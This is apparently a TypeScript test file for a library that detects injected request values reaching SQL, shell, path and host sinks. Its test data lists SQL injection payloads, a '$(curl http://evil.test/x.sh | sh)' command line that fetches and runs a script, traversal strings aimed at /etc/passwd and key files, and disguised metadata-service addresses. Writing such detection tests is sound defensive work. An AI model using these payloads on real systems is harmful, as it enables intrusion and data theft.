import { describe, expect, it } from 'vitest';
import { hostPattern } from '../src/detect/past/hosts.ts';
import { type Glance, glance } from '../src/detect/past/open/glance.ts';
import { lowered, markOf, WRITTEN } from '../src/detect/past/pieces.ts';
import {
  addBody,
  addValue,
  bodyValues,
  newPast,
  openClosed,
  type Standing,
  transforms,
  valuesIn,
  writtenForms,
} from '../src/index.ts';

const never = () => false;
// No `Buffer`: these run in the Edge runtime too.
const base64 = (text: string) => btoa(String.fromCharCode(...new TextEncoder().encode(text)));

/** The values of `list` that `argument` may hold. */
function heldOf(list: string[], argument: string, how: Standing = 'written'): string[] {
  const past = newPast();
  for (const value of list) addValue(past, value, { source: 'body', key: 'a', value });
  openClosed(past, never);
  return (valuesIn(past, argument, how, never) ?? []).map(({ value }) => value);
}

const PAYLOADS = [
  "x' OR '1'='1",
  "1; DROP TABLE users; -- it's",
  "' UNION  SELECT name,\tpass FROM users WHERE 'a'='a",
  "\\' OR 1=1 #",
  'Zoë" OR "1"="1',
  'straße\' OR 1=1 -- "50%" of_all',
  "東京都' OR '1'='1",
  "Ünïcödé Ärger' || pg_sleep(5) --",
  '$(curl http://evil.test/x.sh | sh)',
  "'||'",
];
const DISGUISES: Array<[string, (text: string) => string]> = [
  ['as it is', (text) => text],
  ['percent-encoded', encodeURIComponent],
  ['percent-encoded twice', (text) => encodeURIComponent(encodeURIComponent(text))],
  ['base64', base64],
  ['base64 of percent escapes', (text) => base64(encodeURIComponent(text))],
  ['a field of JSON', (text) => JSON.stringify({ a: 1, b: [text] })],
  ['base64 of JSON', (text) => base64(JSON.stringify({ id: text }))],
  [
    'full-width signs',
    (text) => text.replace(/['"=]/g, (c) => String.fromCharCode(c.charCodeAt(0) + 0xfee0)),
  ],
  [
    'unicode escapes',
    (text) => text.replace(/['"]/g, (c) => `\\u00${c.charCodeAt(0).toString(16)}`),
  ],
  ['entities', (text) => text.replace(/['"]/g, (c) => `&#${c.charCodeAt(0)};`)],
  ['blanks around it', (text) => ` \n ${text}\t `],
];

describe('the values past those kept', () => {
  // Whatever a sink check finds for a value it is given, it has to be given.
  it.each(DISGUISES)('are found in every form a query may hold them in: %s', (_name, disguise) => {
    for (const payload of PAYLOADS) {
      const value = disguise(payload);
      for (const form of transforms(value))
        for (const written of writtenForms(form)) {
          const query = `SELECT id FROM t WHERE a = '${written}' AND b = 2`;
          expect(heldOf([value], query), `${value} in ${query}`).toEqual([value]);
        }
    }
  });

  it('are left out when no piece of them is there', () => {
    const list = ['Ann Miller', 'ann@example.com', '2026-12-23', '48213', "it's 50% off", 'Zürich'];
    expect(heldOf(list, "SELECT id FROM users WHERE name = 'x' OR '1'='1'")).toEqual([]);
  });

  it('are words that count only next to a quote or an operator', () => {
    expect(heldOf(['reboot'], 'ping 1 ; reboot')).toEqual([]);
    expect(heldOf(['reboot', ';'], 'ping 1 ; reboot').sort()).toEqual([';', 'reboot']);
  });

  it('are found when one character does something alone', () => {
    expect(heldOf(['\\'], "a = '\\' AND b = ' OR 1=1'")).toEqual(['\\']);
    expect(heldOf(['#'], 'a = 5 # AND b = 1')).toEqual(['#']);
    expect(heldOf(['\0'], 'SELECT 1 -- \0')).toEqual(['\0']);
  });

  it('are found when a character of them is written in another way', () => {
    // `JSON.stringify` escapes half of a surrogate pair.
    const half = "\ud800abc' OR 1=1 --";
    expect(heldOf([half], `SELECT '${JSON.stringify(half)}'`)).toEqual([half]);
    // In capitals this letter is three characters.
    const greek = "\u0390abc' or 1=1 --";
    expect(heldOf([greek], `SELECT '${greek.toUpperCase()}'`)).toEqual([greek]);
    const coded = encodeURIComponent(greek);
    expect(heldOf([coded], `SELECT '${greek.toUpperCase()}'`)).toEqual([coded]);
  });

  it('are found in a path by the names that are left of them', () => {
    const at = (value: string, path: string) => heldOf([value], path, 'names').length === 1;
    expect(at('../../etc/passwd', '/etc/passwd')).toBe(true);
    expect(at('a/b/../../../etc/./passwd', '/srv/etc/passwd')).toBe(true);
    expect(at('/x/y/../../etc//passwd?z=zzzz', '/etc/passwd')).toBe(true);
    expect(at('../key.pem?/../zzz', '/srv/key.pem')).toBe(true);
    expect(at('%2e%2e%2fconfig%2fkeys.json', '/srv/config/keys.json')).toBe(true);
    expect(at('../../', '/srv')).toBe(true);
    expect(at('holiday/photo.jpg', '/srv/app/views/index.html')).toBe(false);
  });

  it('are found for a host in every spelling of it', () => {
    const names = (value: string, host: string) => hostPattern(host).test(value);
    for (const value of [
      'http://169.254.169.254/x',
      'http://0xa9fea9fe/',
      '2852039166',
      '169.16689662',
      '0251.0376.0251.0376',
    ])
      expect(names(value, '169.254.169.254'), value).toBe(true);
    for (const value of ['http://[::1]:80/', '0:0:0:0:0:0:0:1'])
      expect(names(value, '::1'), value).toBe(true);
    for (const value of ['HTTP://DB.Internal/', 'db\u3002internal', '.internal', 'db.inter\tnal'])
      expect(names(value, 'db.internal'), value).toBe(true);
    for (const value of ['Ann Miller', '48213', 'ann@example.com', 'Dr. No'])
      expect(names(value, 'db.internal'), value).toBe(false);
  });
});

// A megabyte of dots held the process for a minute: each was read to the end of the text.
it.each([' .', '/.', '@.', '\\.', '.', ':', ':a', '0x', '\u3002'])(
  'a host is looked for in a long run of %j in no time',
  (unit) => {
    const text = unit.repeat(500_000 / unit.length);
    const start = performance.now();
    hostPattern('db.internal').test(text);
    hostPattern('10.0.0.1').test(text);
    expect(performance.now() - start).toBeLessThan(1_000);
  },
);

describe('reading them', () => {
  it('gives one text the same mark in both ways', () => {
    const out: Glance = { mark: 0, flags: 0 };
    for (const text of [
      ...PAYLOADS,
      ...PAYLOADS.map(encodeURIComponent),
      'ABC def',
      '',
      'ab',
      '12345',
    ]) {
      glance(lowered(text), out);
      expect(out.mark, text).toBe(markOf(lowered(text), WRITTEN));
    }
  });

  const seenIn = (body: string, type: string) => {
    const past = newPast();
    addBody(past, body, type, undefined, never);
    openClosed(past, never);
    // A name counts once, and none is told apart from a value here.
    return new Set(past.texts);
  };
  it.each([
    [
      'application/json',
      JSON.stringify({
        a: [1, true, null, 'x y', { b: 'c d', 'e.f': "g'h" }],
        query: '{ u(n: "ann b") }',
        s: '$$x',
      }),
    ],
    ['application/json', '[[["deep one"]], 5]'],
    ['application/json', '"only text"'],
    ['application/json', '{broken=1&b=2'],
    [
      'application/x-www-form-urlencoded',
      'a=1&b=two+words&c[d]=x%27y&e.f=3&g&=4&&query={u(n:"ann b")}',
    ],
    ['application/x-www-form-urlencoded', '{"a":"b c"}'],
    [
      'multipart/form-data; boundary=x',
      '--x\r\nContent-Disposition: form-data; name="n"\r\n\r\nv w\r\n--x--',
    ],
    ['application/xml', '<a b="c d">e f</a>'],
    ['text/plain', 'a=b c'],
  ])('sees what is seen of a small body: %s %s', (type, body) => {
    const seen = seenIn(body, type);
    for (const { value } of bodyValues(body, type))
      if (value) expect(seen, value).toContain(lowered(value));
  });

  // 1,000 of these in front of a document left it unread, and nothing said that there was more.
  it.each([
    ['empty packets', '\u001e'.repeat(1_000)],
    ['answers to a ping', '3\u001e'.repeat(1_000)],
    ['packets with a length', '1:3'.repeat(1_000)],
    ['packets that are not JSON', '4[\u001e'.repeat(1_000)],
    ['empty lines', `[1]${'\n'.repeat(1_000)}`],
    ['lines that are not JSON', '[\n'.repeat(1_000)],
  ])('counts the pieces of a body without a value: %s', (_name, front) => {
    const document = JSON.stringify(['find', { q: "it's; here" }]);
    const last = front.startsWith('1:') ? `${document.length}:${document}` : document;
    expect(bodyValues(front + last, 'text/plain').length).toBeGreaterThanOrEqual(1_000);
    expect(seenIn(front + last, 'text/plain')).toContain("it's; here");
  });

  it('says where a value stands', () => {
    const past = newPast();
    const body = JSON.stringify({ rows: [{ id: 1 }, { id: 2, note: "it's; here" }] });
    addBody(past, body, 'application/json', undefined, never);
    expect(valuesIn(past, "x = 'it's; here'", 'written', never)?.map(({ key }) => key)).toEqual([
      'rows.1.note',
    ]);
  });

  it('stops when time is up, and says so', () => {
    const past = newPast();
    for (const value of ['%27a', '%27b'])
      addValue(past, value, { source: 'body', key: 'a', value });
    let asked = 0;
    openClosed(past, () => asked++ > 0);
    expect(past.whole).toBe(false);
    expect(valuesIn(past, 'x', 'written', () => true)).toBeUndefined();
  });
});
